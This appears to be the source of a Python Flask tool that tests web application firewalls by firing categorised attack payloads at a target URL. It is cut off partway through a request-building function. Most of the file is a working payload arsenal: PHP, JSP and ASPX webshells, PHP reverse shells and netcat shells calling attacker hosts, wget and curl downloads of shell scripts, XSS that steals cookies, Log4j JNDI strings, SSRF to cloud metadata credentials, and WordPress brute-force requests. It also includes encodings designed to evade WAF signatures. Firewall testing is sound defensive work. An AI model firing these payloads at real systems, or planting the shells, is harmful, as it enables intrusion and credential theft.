import re
import time
import urllib.parse
import base64
import json
from concurrent.futures import ThreadPoolExecutor
from flask import Flask, render_template, request, jsonify, Response
import requests as http_requests
from requests.structures import CaseInsensitiveDict
from xml.sax.saxutils import escape as escape_xml

app = Flask(__name__)

BROWSER_USER_AGENT = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

# Phrases specific to WAF block pages; generic words such as "denied" also
# appear in ordinary application pages.
WAF_BLOCK_PAGE_SIGNATURES = (
    "request blocked",
    "the requested url was rejected",
    "attention required! | cloudflare",
    "incapsula incident id",
    "mod_security",
)

RATE_LIMIT_CONCURRENCY = 10

INJECTION_POINTS = ("body-param", "json", "xml", "file", "url-param",
                    "header", "cookie", "url-path")

# Injection points whose values applications URL-decode
URL_ENCODED_POINTS = ("body-param", "url-param", "url-path", "cookie")

# Requests that carry a body: GET is coerced to POST, so GET and POST are identical
BODY_SHAPES = ("xml-body", "xml", "form", "graphql", "json-raw", "upload")
BODY_POINTS = ("body-param", "json", "xml", "file")

PHP_SHELL = '<?php system($_GET["cmd"]); ?>'

# Uploaded files: name -> (declared content type, content)
UPLOAD_FILES = {
    "shell.php": ("image/png", PHP_SHELL),
    "shell.pHp": ("application/octet-stream", PHP_SHELL),
    "shell.phtml": ("application/octet-stream", PHP_SHELL),
    "shell.php5": ("application/octet-stream", PHP_SHELL),
    "shell.phar": ("application/octet-stream", PHP_SHELL),
    "shell.php.jpg": ("image/jpeg", PHP_SHELL),
    "shell.jpg.php": ("image/jpeg", "GIF89a" + PHP_SHELL),
    "shell.php%00.jpg": ("image/jpeg", PHP_SHELL),
    "shell.php;.jpg": ("image/jpeg", PHP_SHELL),
    "../../shell.php": ("image/jpeg", PHP_SHELL),
    "shell.jsp": ("application/octet-stream",
                  '<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>'),
    "shell.aspx": ("application/octet-stream",
                   '<%@ Page Language="C#" %><% System.Diagnostics.Process.Start(Request["cmd"]); %>'),
    ".htaccess": ("text/plain", "AddType application/x-httpd-php .jpg"),
    "image.svg": ("image/svg+xml",
                  '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"/>'),
    "hello.txt": ("text/plain", "hello"),  # harmless baseline
}

ATTACK_PAYLOADS = {
    "SQLi": [
        "(select(0)from(select(sleep(15)))v)/*'+(select(0)from(select(sleep(15)))v)+'\"+(select(0)from(select(sleep(15)))v)+\"*/",
        "' OR '1'='1' --",
        "' OR '1'='1' /*",
        "1' ORDER BY 1--",
        "1 UNION SELECT NULL--",
        "' UNION SELECT username, password FROM users--",
        "-1134')  OR JSON_EXTRACT('{\"aKER\": 9648}', '$.aKER') = 9648*7799 AND ('QlYa' LIKE 'QlYa",
        "123) AND 12=12  AND JSON_DEPTH('{}') != 2521",
        "1; DROP TABLE users--",
        "admin'--",
        "1' AND 1=1 UNION ALL SELECT 1,NULL,'<script>alert(1)</script>',table_name FROM information_schema.tables WHERE 2>1--",
        "' HAVING 1=1 --",
        "' GROUP BY columnnames having 1=1 --",
        "1 AND (SELECT COUNT(*) FROM sysobjects) > 0",
        "3;DECLARE @c varchar(255);SELECT @c='ping '+master.sys.fn_varbintohexstr(convert(varbinary,SYSTEM_USER))+'.000.burpcollaborator.net'; EXEC Master.dbo.xp_cmdshell @c;",
    ],
    "XSS": [
        "<script>alert('XSS')</script>",
        "<body onload=alert('test1')>",
        "<IMG SRC=j&#X41vascript:alert('test')>",
        "<svg onload=alert(document.domain)>",
        "<img src=x onerror=alert(document.domain)>/all",
        "'\"onwheel=alert(111)'",
        "javascript:setInterval('ale'+'rt(document.domain)')",
        "confirm.call(null,1)",
        "(alert)(1)",
        "<svg/onload=alert(1)//",
        "'\"onClick=\"(prompt)(1)'",
        "\"'>alert(1)</script><script/1='\"",
        "'\"//Onx=\"\"//onfocus=prompt(1)>'",
        "'\"Onx=() onMouSeoVer=prompt(1)>'",
        "'\"OnCliCk=\"(prompt`1`)'",
        "alert.apply(null, [1])",
        "\"autof<x>ocus o<x>nfocus=alert<x>(1)//",
        "'\"><svg onmouseover=\"confirm&#0000000040document.domain)\"",
        "'\\'\\'-alert(1)//'",
        "__proto__[v-if]=_c.constructor('alert(1)()'",
        "'&lt;svg/onload&equals;alert(1)&gt;'",
        "'\"<p only=1337 onmouseenter=window.location.href=//attacker.site>",
    ],
    "RCE": [
        "ax--exec=`id`--remote=origin",
        "; cat /et'c/pa'ss'wd",
        "cmd=127.0.0.1 && ls /etc",
        "; id",
        "| id",
        "`id`",
        "$(id)",
        "; cat /etc/passwd",
        "| cat /etc/shadow",
        "& ping -c 10 127.0.0.1 &",
        "; wget http://attacker.com/shell.sh",
        "| curl http://attacker.com/shell.sh",
    ],
    "Path Traversal": [
        "/static/img/../../etc/passwd",
        "\\\\::1\\c$\\users\\default\\ntuser.dat",
        "....//....//etc/passwd",
        "..%2f..%2f..%2fetc%2fpasswd",
        "..%252f..%252f..%252fetc%252fpasswd",
        "%2e%2e/%2e%2e/%2e%2e/etc/passwd",
        "....\\\\....\\\\etc\\\\passwd",
        "/etc/passwd%00.jpg",
        "..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
    ],
    "Shell Injection": [
        "';wget http://some_host/sh311.sh'",
        "'|getent+hosts+somehost.burpcollaborator.net.&'",
        "';getent$IFS$9hosts$IFS$9somehost.burpcollaborator.net;echo$IFS$9$((3482*7301));'",
        "'| set /a 3482*7301'",
        "| ls -la",
        "; nc -e /bin/sh attacker.com 4444",
        "& nslookup attacker.com &",
    ],
    "NoSQL Injection": [
        "db.injection.insert({success:1});",
        "true, $where: '99 == 88'",
        "', $or: [ {}, { 'order':'order",
        ";var date = new Date(); do{curDate = new Date();}while(curDate-date<10000)",
        "0;var date=new Date(); do{curDate = new Date();}while(curDate-date<10000)",
        '{"$gt": ""}',
        '{"$ne": 1}',
        '{"$where": "sleep(5000)"}',
    ],
    "XXE": [
        '<!DOCTYPE x SYSTEM "//x/x" > <x>a</x>',
        '<!DOCTYPE x [ <!ENTITY % y SYSTEM "//y/y" > %y; ]><x>a</x>',
        '<!DOCTYPE foo [ <!ELEMENT foo ANY ><!ENTITY xxe SYSTEM "http://host/text.txt" > ] > <foo>&xxe;</foo>',
        '<!DOCTYPE foo [ <!ELEMENT foo ANY ><!ENTITY xxe SYSTEM "expect://id">]><foo>&xxe;</foo>',
        '<?xml version="1.0" encoding="utf-8" standalone="no" ?><xs:schema xmlns:xs="http://www.w3.org/2001/XMLSchema"><xs:include namespace="http://xxe-namespace.yourdomain.com/"/></xs:schema>',
        '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE x [<!ENTITY % xxe PUBLIC "any_text" "http://evil.com/evil.dtd">%xxe;]><root>&xxe;</root>',
    ],
    "SSTI": [
        '<#assign ex = "freemarker.template.utility.Execute"?new()>${ ex("id")}',
        "aaaa\\u0027%2b#{16*8787}%2b\\u0027bbb",
        "{{1337*1338}}",
        "{{config}}",
        "{{self.__init__.__globals__.__builtins__.__import__('os').popen('id').read()}}",
        "${7*7}",
        "<%= 7*7 %>",
    ],
    "LDAP Injection": [
        "(&(uid=admin)(!(&(1=0)(userPassword=q))))",
        "*(|(objectclass=*))",
        "userPassword:2.5.13.18:=123",
        "*)(&",
        "*)(uid=*))(|(uid=*",
    ],
    "CRLF": [
        "%0d%0aSet-Cookie:crlf=injection",
        "%0a%0dSet-cookie:crlf=injection",
        "%25%30%41Set-cookie:crlf=injection",
        "%25%30%41%25%30%44Set-cookie:crlf=injection",
        "%25%30%44%25%30%41Set-cookie:crlf=injection",
        "%25%0a%0aSet-cookie:crlf=injection",
        "%e5%98%8dSet-cookie%3acrlf%3dinjection",
    ],
    "SSI": [
        '<!--#exec cmd="wget http://some_host/shell.txt | rename shell.txt shell.php"-->',
        '<!--#exec cmd="ls" -->',
        '<!--#exec cmd="dir" -->',
        '<!--#include virtual="/etc/passwd" -->',
    ],
    "File Upload": [name for name in UPLOAD_FILES if name != "hello.txt"],
    "Mail Injection": [
        "\\r\\nV100 CAPABILITY\\r\\nV101 FETCH 4791",
        "\\r\\nQUIT\\r\\n",
        "\\nRCPT TO: test@evil.com\\n",
        "test@test.com\\r\\nCC: victim@example.com",
    ],
    # Spring/Struts expression injection (CVE-2022-22965, CVE-2022-22963, CVE-2017-5638)
    "Spring/OGNL": [
        "class.module.classLoader.resources.context.parent.pipeline.first.pattern=test",
        "class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp",
        "class.module.classLoader.URLs[0]=0",
        "${T(java.lang.Runtime).getRuntime().exec('id')}",
        "T(java.lang.Runtime).getRuntime().exec('id')",
        "#{T(java.lang.Runtime).getRuntime().exec('id')}",
        "%{(#a=@java.lang.Runtime@getRuntime()).(#a.exec('id'))}",
        "${7*7}",
    ],
    # Shellshock (CVE-2014-6271 and variants); usually delivered via a request header
    "Shellshock": [
        "() { :;}; echo; echo vulnerable",
        "() { :;}; /bin/bash -c 'id'",
        "() { :;}; /bin/bash -c 'curl http://evil.com/'",
        "() { _; } >_[$($())] { echo vulnerable; }",
        "() { :;}; echo Content-Type: text/plain; echo; /usr/bin/id",
    ],
    "File Upload": [name for name in UPLOAD_FILES if name != "hello.txt"],
    # GraphQL: introspection, batching and injection in the operation itself
    "GraphQL": [
        '{"query":"{__schema{types{name}}}"}',
        '{"query":"{__schema{queryType{name} mutationType{name}}}"}',
        '{"query":"query{__typename}","extensions":{}}',
        '[{"query":"{__typename}"},{"query":"{__typename}"},{"query":"{__typename}"}]',
        '{"query":"mutation{deleteUser(id:1)}"}',
        '{"query":"{user(id:\\"1 OR 1=1\\"){name email}}"}',
        '{"query":"{user(name:\\"<script>alert(1)</script>\\"){id}}"}',
    ],
    # Prototype pollution: __proto__ / constructor keys in a JSON body
    "Prototype Pollution": [
        '{"__proto__":{"polluted":"yes"}}',
        '{"__proto__":{"isAdmin":true}}',
        '{"constructor":{"prototype":{"polluted":"yes"}}}',
        '{"a":{"__proto__":{"polluted":"yes"}}}',
        '{"__proto__.polluted":"yes"}',
    ],
    # Malicious values for specific request headers ("Header: value" each)
    "HTTP Header": [
        "Host: evil.com",
        "X-Forwarded-Host: evil.com",
        "X-Forwarded-For: 127.0.0.1, 169.254.169.254",
        "X-Original-URL: /admin",
        "X-Rewrite-URL: /admin",
        "X-Forwarded-Proto: javascript:alert(1)",
        "Referer: () { :;}; echo vulnerable",
        "User-Agent: ${jndi:ldap://evil.com/a}",
        "X-Api-Version: %0d%0aSet-Cookie: injected=1",
    ],
}

# AWS WAF Managed Rules specific payloads
# Mapped to AWS WAF rule groups for accurate reporting
AWS_WAF_PAYLOADS = {
    "AWS-CRS-Size": [
        "A" * 8192,
        "B" * 16384,
        "param=" + "X" * 10000,
    ],
    "AWS-CRS-SQLi": [
        "' OR 1=1--",
        "1' WAITFOR DELAY '0:0:15'--",
        "'; EXEC xp_cmdshell('dir');--",
        "1 AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--",
        "' UNION ALL SELECT NULL,NULL,CONCAT(0x717a707071,IFNULL(CAST(schema_name AS CHAR),0x20),0x7162627171) FROM INFORMATION_SCHEMA.SCHEMATA#",
        "1; UPDATE users SET password='hacked' WHERE username='admin'--",
        "') OR ('x'='x",
        "1' AND BENCHMARK(10000000,SHA1('test'))--",
        "1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
        "admin' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))--",
    ],
    "AWS-CRS-XSS": [
        '<script>document.location="http://evil.com/?c="+document.cookie</script>',
        '<img src=1 onerror="eval(atob(\'YWxlcnQoMSk=\'))">',
        "<details open ontoggle=alert(1)>",
        '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=alert(1)&gt;">',
        "<svg><animate onbegin=alert(1) attributeName=x dur=1s>",
        '<input onfocus=alert(1) autofocus="">',
        '<marquee onstart=alert(1)>',
        '<video><source onerror="javascript:alert(1)">',
        '<isindex type=image src=1 onerror=alert(1)>',
        "javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/\"/+/onmouseover=1/+/[*/[]/+alert(1)//'>",
    ],
    "AWS-CRS-LFI": [
        "/proc/self/environ",
        "php://filter/convert.base64-encode/resource=index.php",
        "php://input",
        "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=",
        "/var/log/apache2/access.log",
        "/var/log/auth.log",
        "expect://id",
        "file:///etc/shadow",
        "/proc/self/fd/0",
    ],
    "AWS-CRS-RFI": [
        "http://evil.com/shell.txt?",
        "https://raw.githubusercontent.com/test/test/main/shell.php",
        "ftp://evil.com/pub/shell.txt",
        "\\\\evil.com\\share\\shell.php",
        "http://169.254.169.254/latest/meta-data/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://100.100.100.200/latest/meta-data/",
    ],
    "AWS-BadInputs-Log4j": [
        "${jndi:ldap://evil.com/a}",
        "${jndi:rmi://evil.com/a}",
        "${jndi:dns://evil.com/a}",
        "${${lower:j}${upper:n}${lower:d}${upper:i}:${lower:l}dap://evil.com/a}",
        "${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://evil.com/a}",
        "${j${::-n}di:ldap://evil.com/a}",
        "${jndi:ldap://127.0.0.1#evil.com:1389/a}",
        "${${env:BARFOO:-j}ndi${env:BARFOO:-:}${env:BARFOO:-l}dap${env:BARFOO:-:}//evil.com/a}",
        "${${lower:${lower:jndi}}:${lower:ldap}://evil.com/a}",
        "${${upper:jndi}:${upper:ldap}://evil.com/a}",
    ],
    "AWS-BadInputs-JavaDeser": [
        "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA==",
        "aced0005",
        'O:8:"PHPClass":1:{s:4:"test";s:4:"test";}',
        "YToxOntzOjQ6InRlc3QiO3M6NDoidGVzdCI7fQ==",
        "__VIEWSTATE=/wEPDwUKMTAyNjczOTc0Ng==",
    ],
    "AWS-BadInputs-SSRF": [
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "http://169.254.170.2/v2/credentials",
        "http://[fd00:ec2::254]/latest/meta-data/",
        "http://instance-data/latest/meta-data/",
        "http://169.254.169.254/latest/api/token",
        "http://169.254.169.254/latest/user-data/",
        "http://169.254.169.254/latest/dynamic/instance-identity/document",
        "http://2852039166/latest/meta-data/",
        "http://0xA9FEA9FE/latest/meta-data/",
        "http://0251.0376.0251.0376/latest/meta-data/",
        "http://[::ffff:169.254.169.254]/latest/meta-data/",
    ],
    "AWS-BotControl-UA": [
        "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
        "Wget/1.21",
        "curl/7.68.0",
        "python-requests/2.28.0",
        "Go-http-client/1.1",
        "Java/1.8.0_201",
        "libwww-perl/6.05",
        "PHP/7.4.3",
        "sqlmap/1.4",
        "nikto/2.1.6",
        "nmap scripting engine",
        "masscan/1.0",
        "dirbuster",
        "gobuster/3.1",
        "nuclei",
        "httpx",
    ],
    "AWS-RateLimit": [],
}

# WordPress-specific attack payloads (based on WPForce techniques)
WP_PAYLOADS = {
    "WP-XMLRPC": [
        '<?xml version="1.0"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value><string>admin</string></value></param><param><value><string>password123</string></value></param></params></methodCall>',
        '<?xml version="1.0"?><methodCall><methodName>system.multicall</methodName><params><param><value><array><data><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>pass1</string></value></data></array></value></member></struct></value><value><struct><member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>pass2</string></value></data></array></value></member></struct></value></data></array></value></param></params></methodCall>',
        '<?xml version="1.0"?><methodCall><methodName>wp.getOptions</methodName><params><param><value><string>1</string></value></param><param><value><string>admin</string></value></param><param><value><string>admin</string></value></param></params></methodCall>',
        '<?xml version="1.0"?><methodCall><methodName>pingback.ping</methodName><params><param><value><string>http://evil.com/xxe</string></value></param><param><value><string>http://target.com/?p=1</string></value></param></params></methodCall>',
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value>&xxe;</value></param><param><value>test</value></param></params></methodCall>',
        '<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName><params></params></methodCall>',
    ],
    "WP-LoginBrute": [
        "log=admin&pwd=admin&wp-submit=Log+In&redirect_to=%2Fwp-admin%2F&testcookie=1",
        "log=admin&pwd=password123&wp-submit=Log+In&redirect_to=%2Fwp-admin%2F&testcookie=1",
        "log=administrator&pwd=admin123&wp-submit=Log+In&redirect_to=%2Fwp-admin%2F&testcookie=1",
        "log=admin&pwd=P%40ssw0rd&wp-submit=Log+In&redirect_to=%2Fwp-admin%2F&testcookie=1",
        "log=root&pwd=toor&wp-submit=Log+In&redirect_to=%2Fwp-admin%2F&testcookie=1",
        "log=admin&pwd=' OR '1'='1'--&wp-submit=Log+In&redirect_to=%2Fwp-admin%2F&testcookie=1",
    ],
    "WP-Enumeration": [
        "/wp-json/wp/v2/users",
        "/wp-json/wp/v2/users/1",
        "/wp-json/wp/v2/posts?per_page=100",
        "/wp-json/wp/v2/pages?per_page=100",
        "/wp-json/wp/v2/settings",
        "/wp-json/wp/v2/plugins",
        "/wp-json/wp/v2/themes",
        "/?author=1",
        "/?author=2",
        "/?author=3",
        "/wp-json/oembed/1.0/embed?url=http://target.com/",
        "/wp-json/",
        "/?rest_route=/wp/v2/users",
        "/feed/",
        "/wp-sitemap.xml",
    ],
    "WP-PathTraversal": [
        "/wp-config.php",
        "/wp-config.php.bak",
        "/wp-config.php.save",
        "/wp-config.php~",
        "/wp-config.php.old",
        "/wp-config.txt",
        "/../../../wp-config.php",
        "/wp-content/debug.log",
        "/wp-content/uploads/",
        "/wp-includes/version.php",
        "/wp-admin/install.php",
        "/wp-admin/setup-config.php",
        "/.wp-config.php.swp",
        "/wp-content/uploads/wpforms/.htaccess",
        "/wp-content/backups/",
        "/wp-content/backup-db/",
        "/.htaccess",
        "/.htpasswd",
    ],
    "WP-ShellUpload": [
        '<?php system($_GET["cmd"]); ?>',
        '<?php $f=new ReflectionFunction("system");$f->invoke($_GET["cmd"]); ?>',
        "<?php echo shell_exec(base64_decode($_GET['cmd'])); ?>",
        "<?php call_user_func_array('system', array($_GET['cmd'])); ?>",
        "<?php eval(base64_decode($_POST['e'])); ?>",
        '<?php $sock=fsockopen("evil.com",4444);exec("/bin/bash -i <&3 >&3 2>&3"); ?>',
        "<?php passthru($_REQUEST['cmd']); ?>",
        "<?php $s=socket_create(AF_INET,SOCK_STREAM,SOL_TCP);socket_connect($s,'evil.com',4444);$p=proc_open('/bin/sh',array(0=>$s,1=>$s,2=>$s),$pipes); ?>",
        'GIF89a<?php system($_GET["cmd"]); ?>',
    ],
    "WP-SQLi": [
        "' UNION SELECT user_login,user_pass FROM wp_users--",
        "' UNION SELECT user_login,user_email FROM wp_users WHERE ID=1--",
        "1 OR 1=1 UNION SELECT group_concat(user_login,0x3a,user_pass) FROM wp_users--",
        "' UNION SELECT option_value FROM wp_options WHERE option_name='admin_email'--",
        "' UNION SELECT option_value FROM wp_options WHERE option_name='siteurl'--",
        "1; SELECT * FROM wp_users--",
        "' AND (SELECT COUNT(*) FROM wp_users) > 0--",
        "' UNION ALL SELECT NULL,table_name,NULL FROM information_schema.tables WHERE table_schema=database()--",
    ],
    "WP-XSS": [
        '<script>document.location="http://evil.com/?c="+document.cookie</script>',
        '"><img src=x onerror="fetch(\'http://evil.com/steal?c=\'+document.cookie)">',
        "<script>new Image().src='http://evil.com/steal?c='+document.cookie;</script>",
        '[caption width="1" caption=\'<a href="http://onmouseover=alert(1)//\'>XSS\']</a>',
        "<!--[if gte IE 4]><SCRIPT>alert('XSS');</SCRIPT><![endif]-->",
        '<a href="javascript:alert(document.domain)">click</a>',
        "<img src=x onerror=alert(String.fromCharCode(88,83,83))>",
        '{{constructor.constructor("return this")().alert(1)}}',
    ],
    "WP-PluginExploit": [
        "/wp-content/plugins/revslider/temp/update_extract/revslider/shell.php",
        "/wp-content/plugins/gravityforms/change_log.txt",
        "/wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php",
        "/wp-content/plugins/easy-wp-smtp/readme.txt",
        "/wp-admin/admin-ajax.php?action=revslider_show_image&img=../wp-config.php",
        "/wp-admin/admin-ajax.php?action=duplicator_download&file=../wp-config.php",
        "/wp-content/plugins/wordfence/tmp/",
        "/wp-admin/admin-post.php?swp_debug=load_options",
        "/wp-content/plugins/wp-symposium/server/php/index.php",
        "/wp-admin/admin-ajax.php?action=uploadFontIcon",
    ],
}

WP_RULE_GROUP_MAP = {
    "WP-XMLRPC": "WordPress XML-RPC Attack",
    "WP-LoginBrute": "WordPress Login Brute Force",
    "WP-Enumeration": "WordPress Enumeration",
    "WP-PathTraversal": "WordPress Path Traversal",
    "WP-ShellUpload": "WordPress Shell Upload",
    "WP-SQLi": "WordPress SQL Injection",
    "WP-XSS": "WordPress XSS",
    "WP-PluginExploit": "WordPress Plugin Exploit",
}

# Mapping of AWS WAF rule groups for reporting
AWS_RULE_GROUP_MAP = {
    "AWS-CRS-Size": "AWSManagedRulesCommonRuleSet (SizeRestrictions)",
    "AWS-CRS-SQLi": "AWSManagedRulesSQLiRuleSet",
    "AWS-CRS-XSS": "AWSManagedRulesCommonRuleSet (CrossSiteScripting)",
    "AWS-CRS-LFI": "AWSManagedRulesCommonRuleSet (LocalFileInclusion)",
    "AWS-CRS-RFI": "AWSManagedRulesCommonRuleSet (RemoteFileInclusion)",
    "AWS-BadInputs-Log4j": "AWSManagedRulesKnownBadInputsRuleSet (Log4JRCE)",
    "AWS-BadInputs-JavaDeser": "AWSManagedRulesKnownBadInputsRuleSet (JavaDeserialization)",
    "AWS-BadInputs-SSRF": "AWSManagedRulesAmazonIpReputationList / SSRF",
    "AWS-BotControl-UA": "AWSManagedRulesBotControlRuleSet",
    "AWS-RateLimit": "Rate-based Rule",
    "SQLi": "General SQLi",
    "XSS": "General XSS",
    "RCE": "General RCE",
    "Path Traversal": "General Path Traversal",
    "Shell Injection": "General Shell Injection",
    "NoSQL Injection": "General NoSQL Injection",
    "XXE": "General XXE",
    "SSTI": "General SSTI",
    "LDAP Injection": "General LDAP Injection",
    "CRLF": "General CRLF",
    "SSI": "General SSI",
    "Mail Injection": "General Mail Injection",
    "Spring/OGNL": "General Spring / OGNL / SpEL",
    "Shellshock": "General Shellshock",
    "File Upload": "General File Upload",
    "GraphQL": "General GraphQL",
    "Prototype Pollution": "General Prototype Pollution",
    "HTTP Header": "General HTTP Header",
    "Legit-Names": "Legitimate: Names",
    "Legit-Text": "Legitimate: Text",
    "Legit-Technical": "Legitimate: Technical Text",
    "Legit-Structured": "Legitimate: Structured Data",
    **WP_RULE_GROUP_MAP,
}

# Categories sent in a dedicated request shape instead of the injection point
REQUEST_SHAPES = {
    "XXE": "xml-body",
    "File Upload": "upload",
    "WP-ShellUpload": "upload",
    "AWS-BotControl-UA": "UA",
    "WP-Enumeration": "path",
    "WP-PathTraversal": "path",
    "WP-PluginExploit": "path",
    "WP-XMLRPC": "xml",
    "WP-LoginBrute": "form",
    "GraphQL": "graphql",
    "Prototype Pollution": "json-raw",
    "HTTP Header": "raw-header",
}

# Request shapes that are always sent with a fixed method, whatever the UI selects.
# Enumeration, traversal and plugin probes are GET requests for specific URLs.
SHAPE_METHODS = {
    "path": "GET",
}

# Harmless counterpart of each request shape
BASELINE_PAYLOADS = {
    "param": "hello",
    "xml-body": "<root>hello</root>",
    "upload": "hello.txt",
    "UA": BROWSER_USER_AGENT,
    "path": "/waf-tester-baseline",
    "xml": '<?xml version="1.0"?><methodCall><methodName>demo.sayHello</methodName><params></params></methodCall>',
    "form": "testcookie=1",
    "graphql": '{"query":"{__typename}"}',
    "json-raw": '{"ok": true}',
    "raw-header": "X-Test: hello",
}

# Harmless values that resemble attacks. Blocking one is a false positive.
LEGIT_PAYLOADS = {
    "Legit-Names": [
        "O'Brien",
        "D'Angelo & Sons, Inc.",
        "Smith; Jones | Partners",
        "山田 太郎",
        "株式会社Union Select",
        "user+tag@example.com",
    ],
    "Legit-Text": [
        "Please select a room from the list and confirm the order by Friday.",
        "It's 10 or 20 dollars -- I'm not sure which.",
        "The union will select a new leader; members can drop in at any time.",
        "Is 1=1 always true in math class?",
        "Can you script an alert for me?",
        "お問い合わせ: 注文番号 #1234 の配送状況を教えてください。(至急)",
        "Rock & roll > jazz, but blues < everything :)",
        "Long feedback. " * 100,
    ],
    "Legit-Technical": [
        "How do I use SELECT and WHERE in SQL?",
        "Our script tag does not load on Safari",
        "Run npm install && npm start to launch the app",
        "The config file is in /etc on most Linux systems",
        "Price formula: ${price} * {{quantity}}",
        "if (a < b && c > d) return a;",
        "C:\\Users\\Public\\Documents\\report.docx",
    ],
    "Legit-Structured": [
        '{"name": "Alice", "tags": ["a", "b"], "active": true}',
        "<p>Hello <strong>world</strong></p>",
        '<?xml version="1.0"?><order><id>1</id></order>',
        "**bold** and [link](https://example.com/docs?id=1&lang=ja)",
        "https://example.com/search?q=select+shoes&page=2#results",
        "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0In0.c2lnbmF0dXJl",
        "2026-01-31T09:30:00+09:00",
        "-1",
    ],
}

ALL_PAYLOADS = {**LEGIT_PAYLOADS, **ATTACK_PAYLOADS, **{k: v for k, v in AWS_WAF_PAYLOADS.items() if v}, **WP_PAYLOADS}


def encode_payload(payload, encoding):
    if encoding == "plain":
        return payload
    elif encoding == "url":
        return urllib.parse.quote(payload, safe="")
    elif encoding == "double-url":
        return urllib.parse.quote(urllib.parse.quote(payload, safe=""), safe="")
    elif encoding == "base64":
        return base64.b64encode(payload.encode()).decode()
    elif encoding == "unicode":
        utf16 = payload.encode("utf-16-be").hex()
        return "".join(f"\\u{utf16[i:i + 4]}" for i in range(0, len(utf16), 4))
    elif encoding == "mixed-case":
        # Alternate the case of letters, e.g. SeLeCt, to dodge case-sensitive signatures
        out, upper = [], False
        for c in payload:
            if c.isalpha():
                out.append(c.upper() if upper else c.lower())
                upper = not upper
            else:
                out.append(c)
        return "".join(out)
    elif encoding == "whitespace":
        # Swap spaces for tabs, which some keyword-boundary rules miss
        return payload.replace(" ", "\t")
    elif encoding == "html-entity":
        # &#60; instead of <, to dodge XSS signatures that match raw characters
        return "".join(f"&#{ord(c)};" for c in payload)
    return payload


def is_waf_block_page(body):
    body = (body or "").lower()
    return any(signature in body for signature in WAF_BLOCK_PAGE_SIGNATURES)


def classify_response(status_code, body, headers=None):
    headers = CaseInsensitiveDict(headers or {})
    aws_waf_info = {
        h: headers[h]
        for h in ("x-amzn-waf-action", "x-amzn-requestid", "x-amz-cf-id", "server")
        if h in headers
    }

    if status_code == 0:
        return "error", aws_waf_info
    # AWS WAF marks CAPTCHA (405) and Challenge (202) responses with this header
    if "x-amzn-waf-action" in headers:
        return "blocked", aws_waf_info
    # 3xx redirects are not WAF blocks
    if 300 <= status_code < 400:
        return "passed", aws_waf_info
    if status_code in (403, 406, 429, 493) or is_waf_block_page(body):
        return "blocked", aws_waf_info
    # A 5xx without a WAF block page is an origin/gateway failure: undecidable
    if status_code >= 500:
        return "error", aws_waf_info
    return "passed", aws_waf_info


def send_raw(url, method, headers, body, timeout, follow_redirects=True):
    headers = CaseInsensitiveDict(headers)
    headers.setdefault("User-Agent", BROWSER_USER_AGENT)
    with http_requests.Session() as session:
        prepared = session.prepare_request(
            http_requests.Request(method, url, headers=headers, data=body))
        # requests decodes %2e and collapses "../", which would defuse the
        # payload, so put the original path and query back after preparation.
        base = urllib.parse.urlsplit(prepared.url)
        raw = urllib.parse.urlsplit(url)
        prepared.url = urllib.parse.urlunsplit(
            (base.scheme, base.netloc, raw.path or "/", raw.query, ""))
        settings = session.merge_environment_settings(
            prepared.url, {}, None, False, None)
        return session.send(prepared, timeout=timeout,
                            allow_redirects=follow_redirects, **settings)


def send_request(url, method, headers, body, timeout, follow_redirects=True):
    # GET cannot carry the payload body, so send those requests as POST
    if method == "GET" and body is not None:
        method = "POST"
    start = time.time()
    try:
        resp = send_raw(url, method, headers, body, timeout, follow_redirects)
        elapsed = int((time.time() - start) * 1000)
        status, waf_info = classify_response(
            resp.status_code, resp.text[:2000], resp.headers)
        return {
            "http_status": resp.status_code,
            "time": elapsed,
            "status": status,
            "waf_info": waf_info,
        }
    except http_requests.exceptions.Timeout:
        elapsed = int((time.time() - start) * 1000)
        return {"http_status": 0, "time": elapsed, "status": "error",
                "detail": "timeout", "waf_info": {}}
    except Exception as e:
        elapsed = int((time.time() - start) * 1000)
        return {"http_status": 0, "time": elapsed, "status": "error",
                "detail": str(e), "waf_info": {}}


def escape_delimiters(payload, delimiters):
    """Escape only what would cut the payload short; keep valid %XX as is."""
    payload = re.sub(r"%(?![0-9A-Fa-f]{2})", "%25", payload)
    return "".join(f"%{ord(c):02X}" if c in delimiters else c for c in payload)


def multipart_file(filename, content_type, content):
    boundary = "----WafTesterFormBoundary7MA4YWxkTrZu0gW"
    body = (f'--{boundary}\r\nContent-Disposition: form-data; name="file"; filename="{filename}"\r\n'
            f"Content-Type: {content_type}\r\n\r\n{content}\r\n--{boundary}--\r\n")
    return f"multipart/form-data; boundary={boundary}", body.encode()


def prepare_request(target_url, injection_point, encoded_payload, custom_headers,
                    is_bot_ua=False, encoding="plain"):
    headers = dict(custom_headers)
    url = target_url
    body = None

    if is_bot_ua:
        headers["User-Agent"] = encoded_payload
        return url, headers, body

    if injection_point == "url-param":
